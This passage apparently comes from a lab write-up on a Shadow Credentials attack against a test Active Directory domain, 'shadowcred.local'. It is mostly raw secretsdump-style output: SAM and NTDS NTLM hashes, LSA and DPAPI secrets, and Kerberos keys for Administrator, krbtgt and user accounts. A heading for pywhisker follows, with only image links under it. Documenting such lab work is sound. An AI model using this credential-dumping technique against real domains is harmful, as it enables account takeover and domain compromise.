Administrator:500:aad3b435b51404eeaad3b435b51404ee:688639b23849f19bd5448d6a6f980a4d:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
[*] Dumping cached domain logon information (domain/username:hash)
[*] Dumping LSA Secrets
[*] $MACHINE.ACC 
SHADOWCRED\EC2AMAZ-N00SC0L$:aes256-cts-hmac-sha1-96:d7d42a4b28a070052b0904972e8fa85d12ac0d45669e480ac23bc0e1489e79fb
SHADOWCRED\EC2AMAZ-N00SC0L$:aes128-cts-hmac-sha1-96:d21814d0ab4ea77ab5ef3cfd35103dcf
SHADOWCRED\EC2AMAZ-N00SC0L$:des-cbc-md5:7f5b13fbc77501f8
SHADOWCRED\EC2AMAZ-N00SC0L$:plain_password_hex:65b8e9f9889aa0dab32daf768bd6fc8dfed46f8268cee506842491040d391168cf18d8121b76116061c64c4f9cfc02e0b97f1dc8ef29bd7aeb781ec43010775cadd2937b0313a040b0c87c3bb398075f51401e888fed78c22a72ec321d0fdd4a0dc0cbad6115b35e4d2c5385ec8f8ecd6bb085fe7b5a7e50e557d85792ab5246c89f1d67e00bad0eda3c86e57d54220cb22ab693dedbc9ae9baa792004694f2b61c07c5672c1f4ea48e37805ac28c9cc1646e32a9297cd33a813d762cb3f16292a8f94976f496174caa5767cc33505b3f813bda89cc3d89e88281dea371f13d1a0ae84dd9081870460f410bbda5f593c
SHADOWCRED\EC2AMAZ-N00SC0L$:aad3b435b51404eeaad3b435b51404ee:4dc6b7c788b32171f6f5edaa33220b04:::
[*] DPAPI_SYSTEM 
dpapi_machinekey:0xae44fe86b1d606181d16dda63f9c978f91a21d0d
dpapi_userkey:0xc43b6b3a71d176ef38abbe04f9eb24a1e88ac35c
[*] NL$KM 
 0000   B6 96 C7 7E 17 8A 0C DD  8C 39 C2 0A A2 91 24 44   ...~.....9....$D
 0010   A2 E4 4D C2 09 59 46 C0  7F 95 EA 11 CB 7F CB 72   ..M..YF........r
 0020   EC 2E 5A 06 01 1B 26 FE  6D A7 88 0F A5 E7 1F A5   ..Z...&.m.......
 0030   96 CD E5 3F A0 06 5E C1  A5 01 A1 CE 8C 24 76 95   ...?..^......$v.
NL$KM:b696c77e178a0cdd8c39c20aa2912444a2e44dc2095946c07f95ea11cb7fcb72ec2e5a06011b26fe6da7880fa5e71fa596cde53fa0065ec1a501a1ce8c247695
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:4366ec0f86e29be2a4a5e87a1ba922ec:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
krbtgt:502:aad3b435b51404eeaad3b435b51404ee:bdda60103add720cfd72878f9075ff59:::
shadowcred.local\jane.smith:1103:aad3b435b51404eeaad3b435b51404ee:217e50203a5aba59cefa863c724bf61b:::
shadowcred.local\mike.chen:1104:aad3b435b51404eeaad3b435b51404ee:456cfe0d6c015dcfdf49ca12d22c7553:::
shadowcred.local\rachel.torres:1105:aad3b435b51404eeaad3b435b51404ee:d0459d16de8116cf39cfbe433fa1a600:::
shadowcred.local\svc_backup:1106:aad3b435b51404eeaad3b435b51404ee:c37d24e40afd7ca116ac0cfb9553ab65:::
EC2AMAZ-N00SC0L$:1000:aad3b435b51404eeaad3b435b51404ee:4dc6b7c788b32171f6f5edaa33220b04:::
[*] Kerberos keys grabbed
Administrator:aes256-cts-hmac-sha1-96:79a8fc599b3c41c7459d371988a6e3359e882e2cbddb5b282c2c84de00ed8fe4
Administrator:aes128-cts-hmac-sha1-96:070df06548267d495999484230b42a18
Administrator:des-cbc-md5:e6b0d5cd643d2949
krbtgt:aes256-cts-hmac-sha1-96:d7c9927797ef8f766da95a6dde44c363f4433e74adebe088b4ef14c11bf463ca
krbtgt:aes128-cts-hmac-sha1-96:27e3a7b62dc2e204614c41ae3cdc10c6
krbtgt:des-cbc-md5:ce51ad58f1380167
shadowcred.local\jane.smith:aes256-cts-hmac-sha1-96:2d36945bb9a561c192bfe27aa90d268ef5cb65b01b7dde686cfbe80ed80ec6ee
shadowcred.local\jane.smith:aes128-cts-hmac-sha1-96:17a40096d1ce6df6bd2cb1633b38a33b
shadowcred.local\jane.smith:des-cbc-md5:80dc07f7c167191c
shadowcred.local\mike.chen:aes256-cts-hmac-sha1-96:b6c18fe8e38caff78abf25eb328e04388c1dd2d6a4df8d6e107ab81948970685
shadowcred.local\mike.chen:aes128-cts-hmac-sha1-96:2409c58786fa40a058ec61cd2a9d9f05
shadowcred.local\mike.chen:des-cbc-md5:26cbf11525292a25
shadowcred.local\rachel.torres:aes256-cts-hmac-sha1-96:8f74d42702f4155b374c0e9b7b0360b2b3f6b68467679a3e1b9ca3ab821438a3
shadowcred.local\rachel.torres:aes128-cts-hmac-sha1-96:4697b1ac5b9c69c9414d66cf6b6d2468
shadowcred.local\rachel.torres:des-cbc-md5:7554f18af7bc04f2
shadowcred.local\svc_backup:aes256-cts-hmac-sha1-96:1b2d33d90c03f577ee0251d00823465c61934faec365b984c918c6b1876d58fd
shadowcred.local\svc_backup:aes128-cts-hmac-sha1-96:90eb8f9b87ad0759d985e317328b00ba
shadowcred.local\svc_backup:des-cbc-md5:bc68e08567dc43ea
EC2AMAZ-N00SC0L$:aes256-cts-hmac-sha1-96:d7d42a4b28a070052b0904972e8fa85d12ac0d45669e480ac23bc0e1489e79fb
EC2AMAZ-N00SC0L$:aes128-cts-hmac-sha1-96:d21814d0ab4ea77ab5ef3cfd35103dcf
EC2AMAZ-N00SC0L$:des-cbc-md5:d56b4cba07e0a443
[*] Cleaning up...
```

![alt text](image-14.png)

### By pywhisker

![alt text](image-15.png)

![alt text](image-16.png)

![alt text](image-17.png)

![alt text](image-18.png)

![alt text](image-19.png)

![alt text](image-20.png)

